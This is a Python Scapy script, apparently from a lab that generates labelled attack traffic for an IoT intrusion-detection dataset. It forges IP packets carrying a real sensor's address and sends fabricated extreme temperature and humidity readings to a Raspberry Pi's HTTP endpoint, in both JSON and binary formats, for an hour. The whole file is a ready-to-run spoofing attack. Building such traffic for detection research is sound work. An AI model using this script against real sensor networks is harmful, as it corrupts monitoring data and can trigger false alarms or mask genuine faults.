#!/usr/bin/env python3
"""
mitm_2_scapy_spoof.py — Run on VM2 (192.168.1.156)
ROLE: Direct sensor impersonation using Scapy raw packets

Sends fake sensor readings with src_ip=192.168.1.128 (Sensor2)
Pi sees traffic as if it came from real sensor — no ARP needed.

Label: Spoofing_Sensor
Target sensor to impersonate: 192.168.1.128 (Sensor2)
"""

from scapy.all import *
import time
import random
import struct
import json

# ── Config ────────────────────────────────────────────────────────────────────
VM2_IP     = "192.168.1.156"
PI_IP      = "192.168.1.215"
SENSOR_IP  = "192.168.1.128"   # impersonate Sensor2
IFACE      = "eth0"
INTERVAL   = 10                # seconds between spoofed readings
DURATION   = 3600              # total attack duration

# Spoof profiles — extreme values to simulate sensor manipulation
SPOOF_PROFILES = [
    {"temp": 99.9,  "hum": 0.0},    # overheating
    {"temp": -40.0, "hum": 100.0},  # freezing
    {"temp": 35.0,  "hum": 75.0},   # plausible-but-wrong
]

# ── Build raw HTTP POST packet ────────────────────────────────────────────────
def build_json_packet(temp, hum, sport):
    """Build raw TCP packet with HTTP POST /sensor/json payload."""
    body = json.dumps({
        "temperature": temp,
        "humidity":    hum,
        "device":      SENSOR_IP,
    })

    http_request = (
        f"POST /sensor/json HTTP/1.1\r\n"
        f"Host: {PI_IP}:5000\r\n"
        f"Content-Type: application/json\r\n"
        f"Content-Length: {len(body)}\r\n"
        f"Connection: close\r\n"
        f"\r\n"
        f"{body}"
    )

    pkt = IP(src=SENSOR_IP,   # spoof sensor IP
             dst=PI_IP) / \
          TCP(sport=sport,
              dport=5000,
              flags="PA",     # PSH+ACK — data packet
              seq=random.randint(1000, 9999999)) / \
          Raw(load=http_request.encode())

    return pkt


def build_binary_packet(temp, hum, sport):
    """Build raw TCP packet with binary sensor payload (/sensor endpoint)."""
    temp_int = int(temp * 100)
    hum_int  = max(0, int(hum * 100))
    payload  = struct.pack('>hH', temp_int, hum_int)

    http_request = (
        f"POST /sensor HTTP/1.1\r\n"
        f"Host: {PI_IP}:5000\r\n"
        f"Content-Type: application/octet-stream\r\n"
        f"Content-Length: {len(payload)}\r\n"
        f"Connection: close\r\n"
        f"\r\n"
    ).encode() + payload

    pkt = IP(src=SENSOR_IP,
             dst=PI_IP) / \
          TCP(sport=sport,
              dport=5000,
              flags="PA",
              seq=random.randint(1000, 9999999)) / \
          Raw(load=http_request)

    return pkt


# ── Main ──────────────────────────────────────────────────────────────────────
def main():
    print("=" * 60)
    print("Scapy Sensor Spoofing — VM2 (192.168.1.156)")
    print("=" * 60)
    print(f"Impersonating: {SENSOR_IP} (Sensor2)")
    print(f"Target Pi:     {PI_IP}:5000")
    print(f"Interval:      {INTERVAL}s")
    print(f"Duration:      {DURATION}s")
    print(f"Label:         Spoofing_Sensor")
    print()

    end_time = time.time() + DURATION
    cycle    = 0

    try:
        while time.time() < end_time:
            cycle   += 1
            profile  = SPOOF_PROFILES[cycle % len(SPOOF_PROFILES)]
            temp     = profile["temp"] + random.uniform(-0.5, 0.5)
            hum      = profile["hum"]  + random.uniform(-0.5, 0.5)
            sport    = random.randint(49152, 65535)

            # Alternate between JSON and binary
            if cycle % 3 == 0:
                pkt = build_binary_packet(temp, hum, sport)
                mode = "BIN"
            else:
                pkt = build_json_packet(temp, hum, sport)
                mode = "JSON"

            # Send raw — Pi sees src_ip=SENSOR_IP
            send(pkt, iface=IFACE, verbose=False)
            print(f"[{mode}] Sent: src={SENSOR_IP} temp={temp:.1f} hum={hum:.1f}")

            time.sleep(INTERVAL + random.uniform(-1, 1))

    except KeyboardInterrupt:
        print("\n[*] Stopped")

    print(f"[*] Done — sent {cycle} spoofed readings")


if __name__ == "__main__":
    main()
